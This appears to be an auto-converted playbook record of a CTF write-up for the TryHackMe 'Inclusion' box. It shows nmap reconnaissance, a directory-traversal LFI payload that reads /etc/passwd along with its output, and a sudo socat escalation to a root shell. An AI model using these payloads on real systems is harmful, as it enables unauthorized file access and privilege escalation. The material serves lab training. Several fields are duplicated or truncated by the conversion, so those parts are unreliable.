# Recon

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-07AAC34507CF4450`
> Repository: Adamkadaban/CTFs
> Original path: 3.Boxes/TryHackMe/Inclusion/README.md
> Source: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/3.Boxes/TryHackMe/Inclusion/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `networking`
**Platform:** TryHackMe
**Difficulty:** 

## Description

nmap -sC -sV {target_ip} -oN Inclusion.nmap SSH is also open on port 22 The site is running on linux

## Concept

nmap -sC -sV {target_ip} -oN Inclusion.nmap SSH is also open on port 22 The site is running on linux

## Objective

Reproduce the documented solution for Recon and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- nmap
- 1. Guessing file paths
- privesc

## Tools

nmap, socat, python, file

## Phases

### analysis: nmap

nmap -sC -sV {target_ip} -oN Inclusion.nmap SSH is also open on port 22 The site is running on linux

**Expected:** Starting Nmap 7.80 ( https://nmap.org ) at 2020-12-02 00:29 EST
Nmap scan report for {target_ip}
Host is up (0.11s latency).
Not shown: 998 closed ports
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 e6:3a:2e:37:2b:35:fb:47:ca:90:30:d2:14:1c:6c:50 (RSA)
|   256 73:1d:17:93:80:31:4f:8a:d5:71:cb:ba:70:63:38:04 (ECDSA)
|_  256 d3:52:31:e8:78:1b:a6:84:db:9b:23:86:f0:1f:31:2a (ED25519)
80/tcp open  http    Werkzeug httpd 0.16.0 (Python 3.6.9)
|_http-title: My blog
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 35.84 seconds

### analysis: 1. Guessing file paths

Clicking on "View details" on the homepage, we can see a url: http://{target_ip}/article?name=hacking This looks like it's rendering some kind of file We can test for LFI (Local File Inclusion) by doing some directory traversal to look for the /etc/passwd file, which is universal on linux http://{target_ip}/article?name=../../../../../../etc/passwd gives use their /etc/passwd file Based on the users, we can try to get the flags: http://{target_ip}/article?name=../../../../../../home/falcon

**Expected:** root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
systemd-network:x:100:102:systemd Network Management,,,:/run/systemd/netif:/usr/sbin/nologin
systemd-resolve:x:101:103:syst

### privilege_escalation: privesc

Running sudo -l gets the following output: In order to get a root shell, we can use the exec function of socat: socat stdin exec:/bin/sh gets us a root shell We can cat /root/root.txt

Documented artifact:
Matching Defaults entries for falconfeast on inclusion:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User falconfeast may run the following commands on inclusion:
    (root) NOPASSWD: /usr/bin/socat

**Expected:** output: In order to get a root shell, we can use the exec function of socat: socat stdin exec:/bin/sh gets us a root shell We can cat /root/root.

## Source

- Repository: `Adamkadaban/CTFs`
- Path: `3.Boxes/TryHackMe/Inclusion/README.md`
- Commit: `ea683463e77d8867fb31dae4cb4fa6dd3da68852`
- URL: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/3.Boxes/TryHackMe/Inclusion/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
